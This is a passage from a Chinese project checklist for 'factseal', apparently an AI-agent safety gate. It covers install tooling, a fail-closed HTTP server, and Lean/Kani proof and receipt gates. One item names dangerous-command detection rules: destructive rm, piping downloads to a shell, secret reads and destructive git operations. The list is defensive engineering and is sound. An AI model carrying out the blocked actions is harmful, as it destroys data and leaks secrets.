- [x] **5.6 【前端纯壳】Web 策略台在线编辑/校验/保存草稿（调 WASM/服务端，纯渲染）**（P1）｜依赖：5.2、9.1、1A.6｜来源：**roselet** 的 Rust↔前端集成（仅借结构）；校验经 `policy_parse`（WASM）或 `POST /v1/policies/*`（服务端），版本状态/`proof_ref` 门禁全在 Rust/服务端（`design §2.9.1`）。前端只收集表单输入与渲染返回结果，**不含任何校验/版本/门禁业务逻辑**。验收：编辑非法阈值→保存被拒（拒绝原因来自 WASM/服务端返回）；合法→存草稿可下发；页内无业务算法。
- [x] **5.7 形式化保证章节：证明链分层 / 量化范围 / 简化清单**（P1）｜依赖：12.1、12.7｜来源：**google/anneal** TCB/receipt 精神 + **svm-antt** 证明链分层方法论（**只借结构，不引 AnTT/Rattle**），`design §2.16.1/§2.16.2`。在诚实标注文档（`design §3`/`docs/PROMISES.md`）增三小节并与既有四层证据对齐、与「TCB / 明确不覆盖」分栏并列：①「证明链分层表（L0–L6，每层覆盖工具 + 量化范围 + 公理状态 + per）」②「量化范围分类（`forall_inputs`/`exhaustive_domain`/`bounded_model`/`sampled`）」③「`simplifications[]` 简化清单（**项目基线 S1–S7 + 每版本增量**，每项含内容/理由/影响/承担者四要素）」。诚实口径：**明确标注 L0 为全称、L2 为有界模型、L5 为样例级**，禁止把有界/样例表述为「对所有输入」；**N5 不引入 CU/计量模型，停机性以 Kani total + P99（18.3）覆盖（默认假设④）**。补充验收（R-SVMA-1/2）：文档含 L0–L6 每层量化范围且 L2/L5 显式标「有界/样例」；`simplifications` 每项含三要素；无「证明通过=合规无疑」表述。

---

## 6. P1-⑤ 配置中心与结构化可观测

> **阶段 Done（EARS）**：配置集中、版本化、变更留痕可回滚；结构化日志/指标/追踪可见；关键指标越阈值告警；不改形式化内核；P0 零退步。

- [x] **6.1 `config-center` 配置版本化/审计/回滚**（P1）｜依赖：4.1｜来源：**必须新写**（复用 core `policy::parse` 哲学：只调门面参数，不改 `decide_code`）。管理策略来源/阈值/开关/留存期/限流参数/告警阈值，每次变更生成 `config_versions`。验收：变更留痕、可回滚。
- [x] **6.2 `observe` 结构化日志（trace/tenant/verdict/latency，脱敏）**（P1）｜依赖：2.3、15.1｜来源：**必须新写**（脱敏复用 `pii`）。验收：日志含结构化字段且无明文 PII。
- [x] **6.3 指标（判定量/拦截率/延迟直方图/错误/钩子存活）+ 追踪**（P1）｜依赖：6.2｜来源：**必须新写**。验收：指标可见、trace 贯穿「hook-pre→core→store」。
- [x] **6.4 告警阈值（拦截率骤升/证明失败/钩子失效/存储不可用）**（P1）｜依赖：6.3｜来源：**必须新写**。验收：构造阈值越界触发告警。

---

## 7. P2-① 一键安装（`install`，写配置+备份+diff+撤销）

> **阶段 Done（EARS）**：运行安装→写 MCP 配置/hook、原文件备份、打印 unified diff；卸载还原；幂等不重复写；解析失败不破坏原文件；P0 零退步。

- [x] **7.1 【移植】avakill `setup` 一键装 agent → `factseal install <claude|cursor|codearts>`**（P2）｜依赖：2.3｜来源：**avakill** 的 setup 一键装。复制其定位/写入骨架，最小适配到本项目客户端配置文件。验收：`install claude` 生成/更新 `mcpServers`。
- [x] **7.2 【移植】laya-guard `install` → 写配置+备份+diff+卸载还原**（P2）｜依赖：7.1｜来源：**laya-guard** 的 install（备份/diff/撤销）。原文件备份 `*.bak.<ts>`→合并写入（保留既有配置）→打印 unified diff→失败回滚；`uninstall` 幂等删除并还原。验收：安装打印 diff、卸载还原原配置。
- [x] **7.3 幂等与安全（解析失败中止、写后 JSON 自检、失败回滚）**（P2）｜依赖：7.2｜来源：**laya-guard** 离线 fallback 思路。验收：重复安装不重复写；坏 JSON 原文件不被破坏。
- [x] **7.4 【前端纯壳】一键安装图形化 UI（如提供）：纯调用 `install` crate/服务端，纯渲染**（P2·可选）｜依赖：7.1–7.3｜来源：**roselet** 前端集成结构（仅借加载/调用）。安装/卸载/备份/diff 全由 `install` crate（native）或服务端接口完成，前端仅发起请求并展示 diff 文本，**不自行拼配置、不算备份、不做判定**。验收：UI 触发的安装结果与 CLI `install` 一致；页内无业务算法。

---

## 8. P2-② 真实客户端联调（非 printf 模拟）

> **阶段 Done（EARS）**：在真实 Claude Code/Cursor/码道 中安装闸门并触发删除/退款，客户端被真实拦截并拒绝执行；放行操作可执行；留下录像/日志（禁止模拟）；P0 零退步。

- [ ] **8.1 Claude Code `PreToolUse` hook + MCP stdio 真实联调**（P2）｜依赖：7.2、1.6｜来源：**必须新写**（环境真实；`hook-pre`+ticket 骨架 P0 已有）。验收：真实删库/退款被钩子拦下，放行可执行。
- [ ] **8.2 Cursor MCP stdio 真实联调**（P2）｜依赖：7.2、1.6｜来源：**必须新写**。验收：同上，`.cursor/mcp.json` 真实生效。
- [ ] **8.3 码道 MCP stdio 真实联调**（P2）｜依赖：7.2、1.6｜来源：**必须新写**。验收：码道 MCP 设置添加 stdio server 真实拦截。
- [ ] **8.4 联调验收物 + 未挂钩子 vs 挂钩子对比**（P2）｜依赖：8.1–8.3｜来源：**google/anneal** 的 trust-review/boundary-audit 方法论。产出录像/日志（非模拟）+ 三重卡口对比段。验收：三项同框可见（Proof passed + 钩子生效 + 红拦）。

---

## 9. P2-③ HTTP/OpenAPI 服务端 + 客户端 SDK

> **阶段 Done（EARS）**：HTTP/SDK 提交操作返回与三端一致三态与封签；未鉴权/超限/超时 fail-closed；OpenAPI 规范可用；P0 零退步。

- [x] **9.1 `server` crate（axum）骨架 + `POST /v1/decide`**（P2）｜依赖：2.3、3.x、4.1｜来源：**必须新写**（axum 无同类现成；判定复用 `core::decide`）。进程内库调用同一 core，`channel=http`，走 `canonical_op`。验收：HTTP 判定与 CLI 同结论同封签。
- [x] **9.2 中间件链 auth→tenant→rate-limit→timeout→handler→observe**（P2）｜依赖：9.1、3.2｜来源：**必须新写**。401/403/429/504 一律不返回 allow。验收：未鉴权 401、超限 429、超时 504 且无 allow 泄漏。**【§2.15.3 补强 · 统一错误 + 优雅关闭】**：新增 `crates/service/src/error.rs` 的 `ApiError{Unauthorized/Forbidden/BadRequest/NotFound/RateLimited/RequestTimeout/StoreUnavailable/PolicyNotLoaded/Internal}` 经 `IntoResponse` 统一映射 401/403/400/404/429/504/503/500；**错误响应体不含 `verdict` 字段，`ApiError` 与 `Decision` 为不同类型 → 编译期无法把错误当 allow 返回**；panic 由兜底中间件捕获转 `Internal(500)`（**绝不 200**）；中间件洋葱顺序：`observe/trace→request-id→auth→tenant→rate-limit→请求级 timeout→熔断准入(open→review)→handler→（响应阶段）统一错误映射`；优雅关闭：axum `serve(...).with_graceful_shutdown(...)` 监听 `SIGTERM`/`SIGINT`，收信号后①停收新连接②等在途请求完成（上限 `grace_period`，如 10–30s，超时强制退出）③关闭连接池（`PgPool::close().await`），**防半写留痕**（`kill -9` 崩溃窗口诚实标注不覆盖，沿用 §2.13.7）。补充验收：handler 内部错误/panic→返回 5xx/503 而非 allow；收到关闭信号→在途判定正常收尾、无半写留痕、无 allow 泄漏。**【§2.22 补强 · `governance_mw` 认证接入 · 回指 3.5】**：`governance_mw` 在 credential 模式下前置「解析 `Authorization`→`credentials::verify`→身份取自凭据」认证步骤（**认证严格先于限流**，避免未认证流量耗尽全局限流配额）：未认证/凭据无效→**401**（错误体不含 verdict/secret），已认证但 `Auth::can` 否→**403**；`FACTSEAL_AUTH_MODE=header` 时跳过认证、保留读 `x-tenant/x-user`（等价改前行为）。校验通过后**先 remove 再 insert 覆盖写回** `x-tenant/x-user` 为凭据可信值；认证/授权失败写 `auth_failure` 审计（未认证用保留租户 `__auth__`），**审计写失败仍返回 401/403 不放行**。公开端点白名单 `health/healthz/readyz/metrics/alerts` 免认证；`ApiError::Unauthorized(401)`/`Forbidden(403)` 统一映射。补充验收：伪造头 + 无有效凭据→401（头不被采纳）、有效但越权→403（与 401 区分）、认证失败请求不占用限流配额、审计写失败仍拒绝。
- [x] **9.3 OpenAPI 规范 + `/v1/audit`、`/v1/policies`、`/v1/credentials` 接口**（P2）｜依赖：9.1｜来源：**必须新写**（契约依 `design §2.2.3`）。验收：`openapi.json` 覆盖全部接口且可生成客户端。
- [x] **9.4 `sdk` crate（Rust）客户端封装**（P2）｜依赖：9.1｜来源：**必须新写**（只做传输/类型封装，不实现判定）。封装鉴权头/超时/429-5xx 重试/`SdkError`。验收：SDK 判定与三端一致。
- [x] **9.5 HTTP 入参强类型 + `canonical_op` 三端一致并入 e2e**（P2）｜依赖：9.1｜来源：**chime** golden 两段式。JSON 仅在边界解析为强类型、避免 `serde_json::Value` 内部契约。验收：`e2e_parity` 增 HTTP 通道后一致。

---

## 10. P3-① 更多规则纳入 Lean + 对账扩展（可与 P1/P2 并行）

> **阶段 Done（EARS）**：新增纳入的规则在事实域内 Lean↔Rust 逐组合一致；规格仍不引 Rust；门禁 `--selftest` 可红；P0 对账零退步。

- [x] **10.1 危险命令核心分支归约为 Bool 事实进 `GateSpec`**（P3）｜依赖：1.4｜来源：**assay** 的 `FiresSpec`（只写 Bool 语义）。把 `catastrophic-rm/pipe-to-shell/secret-read/git-destructive` 归约为布尔事实并加 `ruleHits`/`verdictOf` 分支。验收：`lake build` 通过，grep 无 Rust 引用。
- [x] **10.2 `Parity` 增加事实维度穷举 2^k**（P3）｜依赖：10.1｜来源：**assay** `Parity`。生成器只调用规格 `verdictOf`、绝不重写判定；打印稳定 CSV。验收：`lake env lean --run Parity.lean` 输出含表头/全组合/分隔段。
- [x] **10.3 `rule_parity.rs` 逐行对账扩展 + 形状校验**（P3）｜依赖：10.2｜来源：**assay** `ruleparity`。三段式 `lake build`→现算表+形状校验（表头/行数/分隔行）→Rust 逐行重算比对，不一致定位到具体组合并阻断。验收：制造一处偏差→定位并失败。
- [x] **10.4 阈值边界段扩展（多真实阈值 × limit-1/limit/limit+1）**（P3）｜依赖：10.2｜来源：**assay** 边界对账。验收：边界见证点 `false/false/true` 全部一致。

---

## 11. P3-② Kani harness 扩展（独立 `kani/`）

> **阶段 Done（EARS）**：解析/合并/解码核心分支有界模型检查通过（不 panic/不溢出/不越界/无 unsafe/确定返回）；注入偏差给具体反例；未装机走离线存档；P0 Kani 零退步。

- [x] **11.1 `kani/parse_harness.rs` 不可信输入解析不 panic**（P3）｜依赖：2.1｜来源：**必须新写** harness（Kani 官方写法）；被测解析对象语义借鉴 **laya-guard**。断言必返回 `Ok/Err`、字段不变量成立、无整数溢出。验收：`cargo kani` 通过；注入 `[i]` 越界给反例。
- [x] **11.2 `kani/merge_harness.rs` 三态合并含 Block 必 Block**（P3）｜依赖：2.2｜来源：**assay** 语义 + Kani。验收：注入溢出/越界→反例失败。
- [x] **11.3 `kani/decode_harness.rs` 解码 `checked_*` 不溢出**（P3）｜依赖：15.3｜来源：**必须新写** harness。base64/hex 长度计算用 `checked_*`。验收：`cargo kani` 通过并给通过结论。
- [x] **11.4 离线预跑存档 `out/kani-report.txt`**（P3）｜依赖：11.1–11.3｜来源：**chime** 两段式存档。未装机则离线跑并存结论+反例样例随仓库提交。验收：报告含通过结论+至少一条反例样例。
- [x] **11.5 Kani function contracts：内核两函数先契约化**（P3）｜依赖：11.4、12.7｜来源：**percolator/percolator-antt**（方法论，不引 AnTT/Aristotle 云）+ design §2.17.5（R-PERC-5）：**默认假设·待确认（迁移粒度）**——仅先对判定内核 `decide_code`/`decide_with_cap_code` 写 `#[kani::requires(...)]`/`#[kani::ensures(...)]` 契约（前置=输入域；后置=返回∈{0,1,2} 且语义等价规格；不变式=负金额 fail-closed），在 `crates/core/tests/proofs_gate.rs` 新增 `#[kani::proof_for_contract]` 的 `contract_check_decide_code`/`contract_check_decide_with_cap_code` 并登记进 `crates/core/kani-list.json` 与 ledger；plain proof（如 K02/K03）改用 `#[kani::stub_verified(...)]` 复用已验证契约，其余 plain proof 保留；迁移判据=某函数被≥2 条 plain proof 重复建模或实现变更引发多 proof 重验时才契约化，否则保留 plain；契约或被契约覆盖的内核实现变更→相关契约 proof 与本 N8 `source_hash` 一起触发重验（stale 红）。验收：两契约经 `#[kani::proof_for_contract]` 证成、plain proof 以已验证契约引用；篡改被契约覆盖的内核实现→契约证明红；`quantification.scope` 仍标 `bounded_model`（写入 PROOF_CHAIN L2 行与 receipt，不升格为「对所有输入」）。
- [x] **11.6 Expected Kani 表 + `UNVERIFIED` 显式非通过**（P3）｜依赖：11.4、12.8｜来源：**percolator/percolator-antt**（方法论，不引 AnTT/Aristotle 云）+ design §2.17.2（R-PERC-2）：新建 `proofs/EXPECTED_KANI.md`（机读块 `<!-- expected-kani:begin (generated; do not edit) -->` + 表列 `harness | expected | tier | note`，每条 `kani-list.json` harness 显式声明 `PASS`/`COUNTEREXAMPLE`（预期反例，用于负向 harness）/`INTRACTABLE`（超预算·有意不证）并附一句判据）+ 机读伴生 `proofs/expected_kani.json`（与 `proof-manifest.json` 的 `kani.expected[]` 同源单处维护）；新增零依赖 `scripts/expected_check.py` 与 `proofs/kani_results.tsv` 逐 harness 比对——`FAIL/TIMEOUT/无任何记录`且期望 `PASS`→记 `UNVERIFIED`（非通过、门禁红，禁止「没报错就算过」）；`FAIL` 带反例且期望 `COUNTEREXAMPLE`→过；`INTRACTABLE`→当且仅当该 harness 在 `proofs/gaps.json`（12.10）登记方过、否则红；接入 `scripts/proof_honesty.sh` 聚合（§2.17.9 步 a）并配至少一变异体（伪造期望/超时样本必令门禁红）。验收：每 harness 有期望声明；超时/无结论→`UNVERIFIED` 且门禁红；标 `INTRACTABLE` 者必在 gaps 出现；期望与实测一致时通过；`--selftest` 对应变异体令门禁红。
- [x] **11.7 零依赖可达性/覆盖报告 + gap map**（P3）｜依赖：11.4、11.6｜来源：**percolator/percolator-antt**（方法论，不引 AnTT/Aristotle 云）+ design §2.17.3（R-PERC-3）：**默认假设·待确认（工具形态）**——自写零依赖 `scripts/kani_reach.py`（**不引 cargo-llvm-cov**，守红线①断网 build、不增构建面）：读 `crates/core/kani-list.json` + `crates/core/tests/proofs_*.rs`，轻量解析每个 `#[kani::proof]` 的直接/间接可达 `core` 函数集合（等价 `rg` 语义），枚举 `crates/core/src/**` 的 `pub fn` 全集减去可达者得**无 harness 可达函数**列表，逐项从 `proofs/gaps.json`/`docs/PROMISES.md` 查兜底证据（属性测试/参考模型差分/Lean 对账/golden）标 `fallback` 或 `none`；产出人读 `proofs/KANI_COVERAGE.md` + 机读 `proofs/reachability.json`（`covered[]`、`uncovered[]{fn,file,fallback,status: covered_by_fallback|GAP}`、`coverage_summary{total_fns,kani_reachable,fallback_only,gap}`）；`--check`：`status=GAP`（无覆盖且无兜底）非空→exit≠0，接入 `proof_honesty.sh` 聚合（§2.17.9 步 b）并配变异体。验收：每个 proof 有覆盖结论；关键未覆盖路径进 gap map 且挂兜底证据；构造无覆盖无兜底→报告标 `GAP`/门禁红；诚实口径——报告「哪些路径没上 Kani」，禁止把无覆盖路径报为「已证明」、有兜底≠已证（按 test/parity/lean 如实标证据类型）。
- [x] **11.8 panic/溢出 PO 清单与合取纪律**（P3）｜依赖：11.3、11.4、12.10｜来源：**percolator/percolator-antt**（方法论，不引 AnTT/Aristotle 云）+ design §2.17.6（R-PERC-6）：据实核对 `crates/core/Cargo.toml` **无 `[profile.release]`**、根 `Cargo.toml` **无任何 `[profile.*]`** → release/部署沿用默认 `overflow-checks=false`（unchecked 整数回绕不 panic 可能得错值），故 PO 强度定为 **no-panic ∧ no-wrap 双列**（**默认假设·待确认（强度）**）；新建 `proofs/po.json`（每可能 panic/unchecked 算术函数单列：`id/function/kind∈{no_panic,no_wrap}/evidence/status∈{proved,conditional,gapped}/note`），**据实初版清单（不虚构内核溢出）**：判定内核 `decide_code`/`decide_with_cap_code` 无算术、no-wrap 平凡，no-panic 由 K01/K09 total proof 覆盖=`proved`；`evidence::chain` 的 `out.len() as u32 + 1`/`i as u32 + 1`（加法）与 `(anchor.len as usize) - 1`（减法下溢，`anchor.len==0` 需防御）需 no-wrap/no-panic PO；`core::redact`（`&chars[start..i]`/`digits[..6]`/`digits[n-4..]`/`n-10`）与 `core::cmdguard`（`cur[14..]`/`cur[5..]`/`cur[6..]`/`cur[8..]`/`cur[4..]`/`s[sh.len()..]`）切片索引需 no-panic PO（规则层不进 Kani 者可标 `gapped` 挂属性测试兜底）；新增零依赖 `scripts/po_check.py` 校验「清单覆盖 + 与 gaps 一致 + 合取引用齐」，接入 `proof_honesty.sh` 聚合（§2.17.9 步 c）并配变异体；**合取纪律**：凡「if-it-returns」条件结论（「若函数正常返回则性质 P 成立」）须与对应 PO（「必正常返回/不回绕」）合取才可宣称 P，`promises.tsv`/receipt 中依赖某 PO 的声明 `statement`/`assumed` 须显式引用 PO id，PO 未 `proved` 时该声明标 `conditional`、不得标无条件 `PROVED`。验收：PO 覆盖全部潜在 panic/unchecked 算术点；任一 PO 无证据→依赖结论降级 `conditional`；构造溢出/panic 输入→对应 PO 红或结论标条件性；`gapped` 须在 `gaps.json` 有对应。

---

## 12. P3-③ CI 化证明 + 机器可读 proof receipt

> **阶段 Done（EARS）**：CI 每次提交自动跑 Lean build+对账+Kani，任一失败即红且零退步；机器可读 receipt（证明/假设/不覆盖三栏 + `proof_chain[]`/`simplifications[]`/`rule_set_hash`/`proof_tool_version`/`manifest_hash`）进 evidence 并可校验；证明链分层机读清单（`PROOF_CHAIN.md`）与 receipt 逐层一致；一键门禁「无洞/无未登记公理」fail-closed 且能红（`--selftest` 3 变异体）；proof 与策略版本/规则组合严格绑定、stale 即失败；P0 零退步。

- [x] **12.1 【移植】google/anneal receipt 三栏 → `ProofReceipt` JSON**（P3）｜依赖：12.x 前置、10.x、11.x｜来源：**google/anneal** 的 receipt（proven/assumed/not_covered）+ TCB 结构。定义 `ProofReceipt{schema_version,policy_id,policy_version,source_hash,commit,lean,parity,kani,proven,assumed,not_covered,recorded_at}`（见 `design §2.3.5`）。验收：三栏齐备、结构可机器解析。**【§2.16.1/2/4 补强 · N1/N2/N8 · R-SVMA-1/2/4】**：在基础字段上**向后兼容新增** `rule_set_hash`（规则组合规范化哈希：`sha256(canonical(allowed_ops 排序 + refund_cap_cents + 各 rule{id,class,version} 排序))`）、`proof_tool_version`（运行时采集 `{lean,kani,cbmc}`）、`manifest_hash`（`proof-manifest.json` 的 sha256）、`simplifications[]`（**基线引用 S1–S7 + 每版本增量**，默认假设③，每项含内容/理由/影响/承担者四要素）、以及 `proof_chain[]`（每层 `covered_by`+`quantification` 结构见 12.7）。均为**证据期 JSON 字段**；`receipt.rs` 运行期三栏仍零依赖手写、与 `simplifications[]` 分属运行期/证据期、不合并不互替。补充验收：receipt 含上述新增字段且可机器解析；`simplifications` 基线 id 在 `PROOF_CHAIN.md`/`PROMISES.md` 存在；削弱某声明的增量简化其对应承诺状态已相应降级（`PROVED→TESTED`/标 `ASSUMED`）。**【§2.19.1 补强 · R-LEAN-1】**：`ProofReceipt` 向后兼容新增证据期字段 `promise_strength[]`（每承诺 `{id, strength, direction, conditional_ref?}`），由 `scripts/proof_receipt.py::build()` 从 `proofs/promises.tsv` 派生，**不改既有绑定哈希语义**（`source_hash`/`manifest_hash`/`rule_set_hash` 计算不变）；该字段与人读台账双落、不互替。补充验收：receipt 含 `promise_strength[]` 且与 promises.tsv 逐条一致；改 promises.tsv 未重生成→stale/新鲜度红。
- [x] **12.2 `scripts/gen-proof-receipt` 生成 + evidence 门禁校验**（P3）｜依赖：12.1｜来源：**moonpub** 的 evidence 体系。`check-evidence` 校验 receipt 存在、`source_hash` 与源码一致、三栏非空、lean/parity/kani 结论为通过。验收：缺失/不一致判失败。**【§2.16.4.2 补强 · N8 evidence 6 项绑定校验（stale 即失败）】**：`check-evidence` 对 `evidence.json.proof_receipt` 逐项校验、任一不符即 stale 失败门禁红：①策略版本绑定（`policy_version == active 版本`）②规则组合绑定（`rule_set_hash == 当前规则组合哈希`）③源码绑定（`source_hash == 当前源码哈希`）④工具绑定（`proof_tool_version` 满足 `manifest.tools` 下限）⑤manifest 绑定（`manifest_hash == sha256(proof-manifest.json)`）⑥三栏齐备（`proven/assumed/not_covered` 均非空）+ 证据链齐备（`proof_chain[]` 覆盖 L0–L6 且量化范围与 `PROOF_CHAIN.md` 一致）。补充验收：逐项篡改上述任一绑定 → stale 失败并指出不符项。
- [x] **12.3 `ci.yml` 增 `proof` job（Lean+对账+Kani）防假绿**（P3）｜依赖：12.2｜来源：**moonpub** gates + **chime** 门禁。验收：任一证明步骤失败→CI 红阻断合并。**【§2.16.3 补强 · proof job 含 honesty 聚合】**：CI `proof` job 由「Lean+对账+Kani」升级为调用聚合 `bash scripts/proof_honesty.sh`（12.8），含 no `sorry`/`admit`、无未登记公理、claim manifest 一致；`scripts/evidence.sh` 的 `run proof-honesty` 改调聚合脚本并在 `evidence.json` 增 `proof_manifest_hash`。补充验收：故意引入未登记 `axiom`/漏声明 → CI 红阻断合并。
- [x] **12.4 门禁 `--selftest` + 形状校验**（P3）｜依赖：12.3｜来源：**moonpub** selftest。PATH 前置假 `lake`/`kani`、注入偏差证明「必红」，好样本不误报。验收：`--selftest` 造偏差→报失败并定位。**【§2.16.3 补强 · `--selftest` 3 变异体】**（据实校正：本项 [x] 仅代表既有 7 变异体 selftest 已完成；「注入未登记 `axiom` / 未登记 `native_decide` / manifest 漏声明某 theorem/harness 三者必令门禁红」的补强由 **12.8** 承载并验收，**不在本项虚勾**）。
- [x] **12.5 `evidence.json` 增 `proof_receipt` + stale 校验**（P3）｜依赖：12.2｜来源：**moonpub** evidence。源码变更而证据未重录→判 stale 失败。验收：改源码不重录→stale 失败。**【§2.16.4 补强 · N8 stale 含绑定】**：stale 校验除 `source_hash` 外，同时校验 `policy_version`/`rule_set_hash`/`manifest_hash`/`proof_tool_version` 绑定（与 12.2 的 6 项一致）；任一变更未重录 → stale 失败。补充验收：仅改规则组合（源码不变）→ stale 失败；仅换 manifest → stale 失败。**【§2.17.7 补强 · 逐函数变更检测（R-PERC-7 · 可选 · 默认暂缓）】**：在 `source_hash` 整份校验之上**可选**提供函数级变更检测——`scripts/changed_fns.py` 记录每函数 `{name,signature_hash,body_hash,callees}` 到 `proofs/fn_fingerprint.json`，改版后逐函数比对：未变函数→其旧证明可复用（跳过重跑）、入口类型/契约变更→依赖证明标「需重建」、**fail-closed**——无法确定「未变」即按「已变」处理（保守重录）。**默认暂缓**（`source_hash` 全量保守已保证正确性、逐函数仅成本优化增维护面）；`source_hash` 全量校验始终作最终兜底、不改变 N8 stale 判定基线。补充验收（若启用）：改无关函数→其证明可复用、相关函数重验；改入口类型→依赖证明全部标「需重建」；无法判定→保守重录。
- [x] **12.6 `factseal proof --json` 展示 receipt**（P3）｜依赖：12.1｜来源：**必须新写**（薄壳）。与 Web 策略台展示同一 receipt。验收：`proof --json` 输出三栏 JSON。
- [x] **12.7 证明链分层机读清单：`docs/PROOF_CHAIN.md` + `ProofReceipt.proof_chain[]`（N1 · R-SVMA-1）**（P3）｜依赖：12.1、10.x、11.x｜来源：**svm-antt** 证明链分层 + 量化范围方法论（**只借结构，不引 AnTT/Rattle**），`design §2.16.1`。①新建 `docs/PROOF_CHAIN.md`：固定骨架 + 机读生成块 `<!-- proof-chain:begin (generated by scripts/proof_check.py --write-chain; do not edit) -->`…`<!-- proof-chain:end -->`，分层表（层/名称/覆盖工具/量化范围/公理状态/per/关联承诺/证据 ID）由 `proofs/promises.tsv`+`ledger.tsv`+`proof-manifest.json` 生成，含生成统计行 + 诚实边界块（引 §3：L2 有界、L5 样例、禁夸大）+ 尾部「如何复核」命令块（`bash scripts/proof_honesty.sh`）；②扩展 `scripts/proof_check.py` 增 `--write-chain` 生成上述块；③`ProofReceipt.proof_chain[]` 每层机读字段 `{layer,name,artifact[],covered_by,quantification{scope,detail},axioms[],per,status,evidence[]}`，`covered_by ∈ lean|kani|parity|golden|e2e|test|contract`、`quantification.scope ∈ forall_inputs|exhaustive_domain|bounded_model|sampled`、`per ∈ per_proof|per_build|per_call`；④生成块与 `proof_chain[]` **逐层一致**（缺层/多层/量化范围不符 → 12.8 门禁红）。**落地形态 = 文档 + receipt 双落（默认假设②，design §2.16.5）**；**仅文档/脚本/证据期产物，不入 `core`/`evidence` 依赖、不破断网 build 红线**。验收：`proof_check.py --write-chain` 生成块与 receipt `proof_chain[]` 逐层一致；L0=`forall_inputs`/L1=`exhaustive_domain`/L2=`bounded_model`/L3–L6=`sampled` 标注正确，无把有界/样例夸大表述。**【§2.19.1 补强 · R-LEAN-1】**：分层表增「强度（strength）/方向（direction）」两列，与 `proofs/promises.tsv` 新增列逐条一致；`--check` 做新鲜度校验（promises 变动未刷新 → exit≠0）；诚实口径——`strength` 与 `quantification.scope` 正交并列（scope 管覆盖多广、strength 管对哪一层/何种条件成立），禁把 `model=PROVED` 表述为「编译码层已证」。补充验收：表含强度/方向两列且与台账一致；手改 PROOF_CHAIN 未同步→`--check` 红。
- [x] **12.8 一键证明门禁「无洞/无未登记公理」+ claim manifest（N4 · R-SVMA-3）**（P3）｜依赖：12.2、12.7、10.3、11.4｜来源：**svm-antt** `antt check` 一键门禁方法论 + **moonpub** gates/evidence，`design §2.16.3`。**（a）`scripts/proof_honesty.sh` 聚合流水线（严格 `set -euo pipefail`，fail-closed，exit 0 当且仅当全通过）**：①`cd lean && lake build`（未装机 SKIP 记 `unverified`；CI 必装）②`python3 scripts/proof_check.py`（no `sorry`/`admit` + 承诺↔证据↔源码三方 + parity 行数 + 新鲜度）③`python3 scripts/proof_check.py --axioms`（`axiom`/`native_decide`/`bv_decide` 对照 manifest 白名单 + claim 集合相等，算法见 §2.16.3.3）④`cargo test -p factseal-core --test rule_parity`（穷举对账 50→2^k）⑤`bash scripts/kani.sh`（12 条 harness 无 FAIL/TIMEOUT，未装机读 `offline_archives` 否则 fail-closed 阻断）；扩展 `scripts/proof_check.py` 增 `--axioms`。**（b）`proof-manifest.json`（「无未登记公理」判定唯一事实源）**：`{schema_version,claims{承诺 id→{lean[],kani[],parity}},lean{allowed_axioms[],allowed_trusted_extensions[]},kani{manifest_ref},tools{lean,kani,cbmc 下限},offline_archives[]}`；`allowed_axioms` 仅列 Lean 内核/标准库公理，`native_decide`/`bv_decide` **显式登记进 `allowed_trusted_extensions` 白名单**（默认假设①，非隐式放行）。**（c）`gates.toml` 新增 `proof` 聚合门禁**（`cmd=bash scripts/proof_honesty.sh`、`stage=ci`、`scope=all-files`、`required=true`、`slow=true`；既有 `kani`/`lean-build` 保留为细粒度诊断；见 19.8）。**（d）`--selftest` 增 3 变异体**（注入未登记 `axiom`、注入未登记 `native_decide`、manifest 漏声明某 theorem/harness）**必须令门禁红**（证明门禁非摆设）。**fail-closed 硬约束 + 只借方法论不引 AnTT/Rattle、脚本为开发期工具不入 `core`/`evidence` 依赖、零 panic、不破断网 build**。验收：注入 `sorry`/未登记 `axiom`/漏跑某声明 → `proof_honesty.sh` exit≠0 且 CI 红；manifest 与实数一致时 exit 0；`--selftest` 3 变异体全部变红；`gates.toml` `proof` gate 生效。**【§2.19.3 增补 · 定理级公理审计 · R-LEAN-3】**：`scripts/proof_check.py` 增 `--axioms-deep`——对 `lean/` 中每条被 ledger 引用/声明的定理，用 `lake env lean` 跑 `#print axioms <theorem>` 取**传递公理依赖集**，断言 ⊆ `proof-manifest.json` 的 `allowed_kernel_axioms`（默认 `["propext","Classical.choice","Quot.sound"]`）；manifest 向后兼容新增 `allowed_kernel_axioms`/`allowed_trusted_extensions`/`trusted_extension_axioms`——`native_decide`/`bv_decide` 若被使用，其引入公理（如 `Lean.ofReduceBool`）**必须**在 `trusted_extension_axioms` 显式登记、否则 fail-closed，默认尽量不用；`sorryAx`/任意自定义 `axiom`/未登记 extension 公理 → 非零退出、CI 红；未装 Lean 时 SKIP 记 `unverified`（CI 必装）。作为 `proof_honesty.sh` 聚合的**步 h**（不新增独立 gate，沿用 `proof` gate），并配 `--selftest` 变异体（注入「定理额外依赖某 axiom」→ 门禁必红）。诚实口径：白名单公理属 Lean 内核/TCB 工具链，本审计只保证「不依赖**额外**公理或 `sorryAx`」，**不**证公理本身真伪。补充验收：注入一条依赖非白名单公理的定理→`proof_honesty.sh` exit≠0 且 CI 红；依赖集 ⊆ {propext,Classical.choice,Quot.sound}→通过；用 `native_decide` 未登记 `Lean.ofReduceBool`→红；`--selftest` 变异体必红（先 warn 后转硬门禁）。
- [x] **12.9 证明进度路线图（`proofs/ROADMAP.md` 机读生成）**（P3）｜依赖：12.7、12.10、11.6｜来源：**percolator/percolator-antt**（方法论，不引 AnTT/Aristotle 云）+ design §2.17.1（R-PERC-1）：新建零依赖 `scripts/proof_roadmap.py`（`--write`/`--check`），从**唯一事实源** `proofs/{promises,ledger,kani_results}.tsv` + `proofs/gaps.json`（12.10）+ `proofs/EXPECTED_KANI.md`（11.6）派生 `proofs/ROADMAP.md` 机读块（`<!-- proof-roadmap:begin (generated by scripts/proof_roadmap.py --write; do not edit by hand) -->`）三张表——**按层**（对齐 `PROOF_CHAIN.md` **实际层号 L0–L5，不硬编码层数**）/按领域（kernel/spec/system/rule，对齐 `promises.level`）/按阶段（P0–P5）各含「已证/总数/待证」+ 证据类型计数（Lean/Kani/parity/test/golden/e2e/gate），含生成统计行（合计、各 status 分布、gaps 计数、`UNVERIFIED` harness 计数）+ 诚实边界块（引 §3：已证≠规则合法、有界≠全称、gapped≠已证）+ 尾部「如何复核」命令块；机读伴生 `proofs/roadmap.json`（`{by_layer[],by_level[],by_phase[],totals{gap,unverified},generated_from{...}}`，仅引用不内嵌）；**计数口径**：`已证` 仅计 `status=PROVED` 且 evidence 非空、所引 Kani/Lean 证据均 PASS/存在者，`待证=计划总数−已证−显式 gap`，`TESTED/HEURISTIC/ASSUMED/gapped` 不计入已证（杜绝虚增）；`--check` 重算并逐字节比对，手改/台账变动未刷新→exit≠0，接入 `proof_honesty.sh` 